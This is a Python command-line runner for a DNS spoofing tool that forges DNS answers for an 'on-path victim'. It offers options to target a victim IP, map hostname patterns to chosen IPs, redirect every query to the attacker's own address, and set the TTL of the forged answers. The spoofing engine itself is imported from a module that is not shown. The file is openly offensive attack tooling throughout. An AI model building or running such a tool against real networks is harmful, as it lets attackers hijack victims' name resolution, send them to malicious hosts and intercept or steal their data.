"""Command-line runner for the DNS spoofer."""

from __future__ import annotations

import argparse
import logging
import os
import sys

from .rules import SpoofRules
from .spoofer import DnsSpoofer, own_ip


def _require_root() -> None:
    geteuid = getattr(os, "geteuid", None)
    if geteuid is not None and geteuid() != 0:
        sys.exit("[dns_spoof] needs raw-socket access -- re-run with sudo / as root.")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="dns_spoof",
        description="Forge DNS answers for an on-path victim.",
    )
    parser.add_argument("-i", "--iface", help="interface to sniff on (default: Scapy's)")
    parser.add_argument(
        "--victim",
        help="only spoof queries from this victim IP",
    )
    parser.add_argument(
        "--host",
        action="append",
        default=[],
        metavar="PATTERN=IP",
        help="rule",
    )
    parser.add_argument(
        "--config", help="load rules from a JSON"
    )
    parser.add_argument(
        "--redirect",
        metavar="IP",
        help="redirect IP for --all",
    )
    parser.add_argument(
        "--all",
        action="store_true",
        help="catch-all: spoof EVERY query to --redirect",
    )
    parser.add_argument(
        "--ttl", type=int, default=300, help="TTL on forged answers"
    )
    parser.add_argument(
        "--no-aaaa",
        action="store_true",
        help="do not touch IPv6 queries at all",
    )
    parser.add_argument(
        "--count",
        type=int,
        default=0,
        help="stop after N sniffed queries",
    )
    parser.add_argument("-v", "--verbose", action="store_true", help="debug logging")
    return parser


def build_rules(args: argparse.Namespace) -> SpoofRules:
    rules = SpoofRules.from_file(args.config) if args.config else SpoofRules()
    if args.host:
        rules.add_many(
            (p.split("=", 1)[0], p.split("=", 1)[1])
            for p in args.host
            if "=" in p
        )
        bad = [p for p in args.host if "=" not in p]
        if bad:
            sys.exit(f"[dns_spoof] malformed --host (need PATTERN=IP): {bad}")

    if args.all:
        redirect = args.redirect or own_ip(args.iface)
        rules.add("*", redirect)

    if not rules:
        sys.exit(
            "[dns_spoof] no rules given. Use --host, --config, or --all. "
            "See --help."
        )
    return rules


def main(argv: list[str] | None = None) -> None:
    args = build_parser().parse_args(argv)
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s [%(name)s] %(message)s",
        datefmt="%H:%M:%S",
    )
    _require_root()

    rules = build_rules(args)
    spoofer = DnsSpoofer(
        rules=rules,
        iface=args.iface,
        victim_ip=args.victim,
        ttl=args.ttl,
        answer_aaaa=not args.no_aaaa,
    )
    spoofer.run(count=args.count)


if __name__ == "__main__":
    main()
